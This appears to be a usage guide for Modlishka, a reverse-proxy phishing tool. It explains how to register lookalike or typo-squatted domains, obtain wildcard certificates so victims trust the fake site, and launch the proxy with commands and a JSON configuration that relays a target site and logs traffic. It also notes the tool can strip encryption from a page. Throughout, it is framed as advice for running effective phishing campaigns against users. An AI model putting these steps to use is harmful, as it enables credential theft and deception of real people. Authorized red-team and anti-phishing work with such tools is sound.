## 1. Prerequisites

To run a good campaign you will need:

* a registered domain name
* a wildcard SSL certificate 

Note: These are actually optional if you don't want to run over TLS or register your own domain.

### Register a domain:

Before you start any e-mail phishing campaign, you will need a credible domain name. 
Obviously, in order to minimize the risk of being easily spotted by the user the chosen domain should be as similar to the original as possible.

The registered domain should point to the server where Modlishka is currently running.

Add '**A**' record with the right IP address and a wildcard '**CNAME**' '*' record. 

All subdomains should resolve to the same IP address.

Modlishka currently supports the following domain schemes:

**a. _'One to One'_ Domain translation**

Example: victim.cc or victin.com for the target domain victim.com 
Tip: Try to find domain names with different tlds or that are mistyped.

**b. _'Nested'_ domain translation**

Example: victim.com.α.host
Tip: Try to find the shortest possible domain name and include the target domain as a subdomain.

The choice of the right approach is yours. There are a lot of different registrars out there which you can use to find you perfect domain.

### Fetch an SSL certificate

SSL certificate in most cases gives a victum user an impression that the website is trusted. 
If you want to raise the effectiveness of your campaigns you should also get one for your phishing domain. 

Modlishka requires a wildcard certificate for you phishing domain, which can be obtained manually through one of your registrars or you can use LetsEncrypt and acme.sh script to automate this part. You will need a PEM certificate and key in order to use it with Modlishka.

There's a plugin called 'letsencrypt' that is basically a wrapper around 'acme.sh' script. It will however, fetch a certificate and pre-generate a JSON config file for you.

Use the following command to generate JSON configuration file with a certificate for 'nested' domain:

    ./proxy -plugins letsencrypt -acmeDNSMethod dns_aws -acmeDomain example.com.evildomain.co -acmePath acme.sh/acme.sh -acmeOuput /tmp/

or this for a simple '1:1' translation:

    ./proxy -plugins letsencrypt -acmeDNSMethod dns_aws -acmeDomain evildomain.co -acmePath acme.sh/acme.sh -acmeOuput /tmp/



## 2. Using the tool

You can use and configure Modlishka through the command line parameters. 

The following command will launch the proxy without any encryption (it's also a great way to MITM pages and strip encryption from the whole communication channel for the target web page) 

    ./sudo ./dist/proxy   -target https://target-domain.com -phishing phishing.dev -listeningPort 80
 
where the **target** parameter points to the domain that should be proxied (url scheme should be included)
and **phishing** defines the phishing domain. 

A better and more convenient approach is to use JSON configuration files. You can find example files [here](https://github.com/drk1wi/Modlishka/templates/).

    ./sudo ./dist/proxy   -config you.config.json

Note: Ensure to add a certificate to the configuration file if you want to serve pages over TLS.

Example configuration file:

    {
      "phishingDomain": "phishing-domain.com.dev",
      "listeningPort": "443",
      "listeningAddress": "127.0.0.1",
      "target": "https://target-domain.com",
      "targetResources": "",
      "targetRules":         "PC9oZWFkPg==:",
      "terminateTriggers": "",
      "terminateRedirectUrl": "",
      "trackingCookie": "id",
      "trackingParam": "id",
      "useTls": true,
      "jsRules":"",
      "debug": true,
      "logPostOnly": false,
      "disableSecurity": false,
      "log": "requests.log",
      "plugins": "all",
      "cert": "",
      "certKey": "",
      "certPool": ""
    }


